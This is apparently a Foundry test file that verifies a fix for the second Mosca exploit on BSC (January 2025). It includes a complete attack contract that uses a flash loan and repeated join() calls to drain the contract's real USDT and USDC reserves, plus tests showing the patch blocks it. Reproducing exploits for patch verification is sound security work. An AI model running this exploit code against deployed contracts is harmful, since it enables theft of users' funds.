// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the second Mosca exploit (BSC, Jan 2025).
//
// The fix (patch/fix.diff): join() credits the member from the newly deposited
// `amount` only (`baseAmount = amount * 1000 / 1015`) instead of from
// `amount + diff`, where `diff` was the member's own existing balance above 127.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/Mosca.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-01-Mosca2_exp -vv

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IDODOLike {
    function flashLoan(uint256 baseAmount, uint256 quoteAmount, address assetTo, bytes calldata data) external;
}

interface IMoscaLike {
    function join(uint256 amount, uint256 _refCode, uint8 fiat, bool enterpriseJoin) external;
    function withdrawFiat(uint256 amount, bool isFiat, uint8 fiatToWithdraw) external;
    function users(address)
        external
        view
        returns (
            uint256 balance,
            uint256 balanceUSDT,
            uint256 balanceUSDC,
            uint256 nextDeadline,
            uint256 bonusDeadline,
            uint256 runningCount,
            uint256 inviteCount,
            uint256 refCode,
            uint256 collectiveCode,
            address walletAddress,
            bool enterprise
        );
}

address constant DPP = 0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476;
address constant MOSCA = 0xd8791F0C10B831B605C5D48959EB763B266940B9;
address constant USDT = 0x55d398326f99059fF775485246999027B3197955; // "BUSD" in the PoC (BSC-USD)
address constant USDC = 0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d;

/// The DeFiHackLabs attack from test/Mosca2_exp.sol (inline in the test there), as a
/// standalone contract so it runs against both versions. Same calls, same constants.
contract Mosca2Attacker {
    function run() external {
        IDODOLike(DPP).flashLoan(0, 7_000_000_000_000_000_000_000, address(this), abi.encode("0xdead"));
    }

    function DPPFlashLoanCall(address, uint256, uint256 quoteAmount, bytes calldata) external {
        IERC20Like(USDT).approve(MOSCA, type(uint256).max);
        IERC20Like(USDC).approve(MOSCA, type(uint256).max);
        for (uint256 i = 0; i < 7; i++) {
            IMoscaLike(MOSCA).join(1_000_000_000_000_000_000_000, 0, 1, false);
        }
        IMoscaLike(MOSCA).withdrawFiat(18_671_180_855_284_200_248_407, false, 1);
        IMoscaLike(MOSCA).withdrawFiat(26_648_013_000_000_000_000_000, false, 0);
        IERC20Like(USDT).transfer(DPP, quoteAmount);
    }
}

contract Mosca2PatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xd8791f0c10b831b605c5d48959eb763b266940b9.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 45_722_243);
        vm.label(MOSCA, "Mosca");
        vm.label(USDT, "USDT");
        vm.label(USDC, "USDC");
        vm.label(DPP, "DODO DPP");
    }

    function _applyPatch() internal {
        vm.etch(MOSCA, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _balance(address who) internal view returns (uint256 bal) {
        (bal,,,,,,,,,,) = IMoscaLike(MOSCA).users(who);
    }

    /// Control: on the original code the same attack empties Mosca's USDC and USDT.
    function test_vulnerable_drainsReserves() public {
        uint256 moscaUsdtBefore = IERC20Like(USDT).balanceOf(MOSCA);
        uint256 moscaUsdcBefore = IERC20Like(USDC).balanceOf(MOSCA);
        Mosca2Attacker attacker = new Mosca2Attacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: Mosca USDT before", moscaUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: Mosca USDC before", moscaUsdcBefore, 18);
        emit log_named_decimal_uint("vulnerable: Mosca USDT after", IERC20Like(USDT).balanceOf(MOSCA), 18);
        emit log_named_decimal_uint("vulnerable: Mosca USDC after", IERC20Like(USDC).balanceOf(MOSCA), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", IERC20Like(USDT).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker USDC profit", IERC20Like(USDC).balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("vulnerable: attacker Mosca balance left", _balance(address(attacker)), 18);
        assertEq(IERC20Like(USDC).balanceOf(MOSCA), 0, "Mosca's USDC is drained");
        assertLe(IERC20Like(USDT).balanceOf(MOSCA), 1, "Mosca's USDT is drained (1 wei rounding dust)");
        assertEq(IERC20Like(USDC).balanceOf(address(attacker)), moscaUsdcBefore, "attacker takes all the USDC");
        assertGt(IERC20Like(USDT).balanceOf(address(attacker)), 11_000e18, "attacker nets over 11,000 USDT");
    }

    /// Patched: the same attack reverts in withdrawFiat; Mosca keeps every token.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 moscaUsdtBefore = IERC20Like(USDT).balanceOf(MOSCA);
        uint256 moscaUsdcBefore = IERC20Like(USDC).balanceOf(MOSCA);
        uint256 dppUsdtBefore = IERC20Like(USDT).balanceOf(DPP);
        Mosca2Attacker attacker = new Mosca2Attacker();

        vm.expectRevert(bytes("Insufficient balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: Mosca USDT after", IERC20Like(USDT).balanceOf(MOSCA), 18);
        emit log_named_decimal_uint("patched: Mosca USDC after", IERC20Like(USDC).balanceOf(MOSCA), 18);
        assertEq(IERC20Like(USDT).balanceOf(MOSCA), moscaUsdtBefore, "Mosca keeps its USDT");
        assertEq(IERC20Like(USDC).balanceOf(MOSCA), moscaUsdcBefore, "Mosca keeps its USDC");
        assertEq(IERC20Like(USDT).balanceOf(DPP), dppUsdtBefore, "flash loan unwound");
        assertEq(IERC20Like(USDC).balanceOf(address(attacker)), 0, "no USDC profit");
        assertEq(IERC20Like(USDT).balanceOf(address(attacker)), 0, "no USDT profit");
    }

    /// Patched: the 7 joins themselves now credit only what was paid in (957.22 each),
    /// so the attacker's balance cannot cover the withdrawal it needs.
    function test_patched_joinsCreditOnlyDeposits() public {
        _applyPatch();
        address attacker = makeAddr("attacker");
        deal(USDT, attacker, 7_000e18);
        vm.startPrank(attacker);
        IERC20Like(USDT).approve(MOSCA, type(uint256).max);
        uint256 perJoin = (uint256(1_000e18) * 1000) / 1015 - 28e18; // 957.22 after the 28 join fee
        for (uint256 i = 1; i <= 7; i++) {
            IMoscaLike(MOSCA).join(1_000e18, 0, 1, false);
            assertEq(_balance(attacker), perJoin * i, "each join adds the same credit");
        }
        emit log_named_decimal_uint("patched: balance after 7 joins", _balance(attacker), 18);
        vm.expectRevert(bytes("Insufficient balance"));
        IMoscaLike(MOSCA).withdrawFiat(18_671_180_855_284_200_248_407, false, 1);
        vm.stopPrank();
    }

    /// Patched: an honest member still joins, tops up and withdraws as before.
    function test_patched_joinAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(USDT, alice, 2_000e18);
        vm.startPrank(alice);
        IERC20Like(USDT).approve(MOSCA, type(uint256).max);

        IMoscaLike(MOSCA).join(1_000e18, 0, 1, false);
        uint256 afterFirst = _balance(alice);
        assertEq(afterFirst, (uint256(1_000e18) * 1000) / 1015 - 28e18, "first join credit unchanged by the fix");

        IMoscaLike(MOSCA).join(1_000e18, 0, 1, false);
        assertEq(_balance(alice), afterFirst * 2, "second join adds the same credit, no compounding");

        uint256 usdtBefore = IERC20Like(USDT).balanceOf(alice);
        IMoscaLike(MOSCA).withdrawFiat(500e18, false, 1);
        vm.stopPrank();

        assertEq(IERC20Like(USDT).balanceOf(alice) - usdtBefore, (uint256(500e18) * 1000) / 1015, "withdrawal paid");
        assertEq(_balance(alice), afterFirst * 2 - 500e18, "balance debited");
        emit log_named_decimal_uint("patched: alice balance after 2 joins + withdraw", _balance(alice), 18);
    }
}
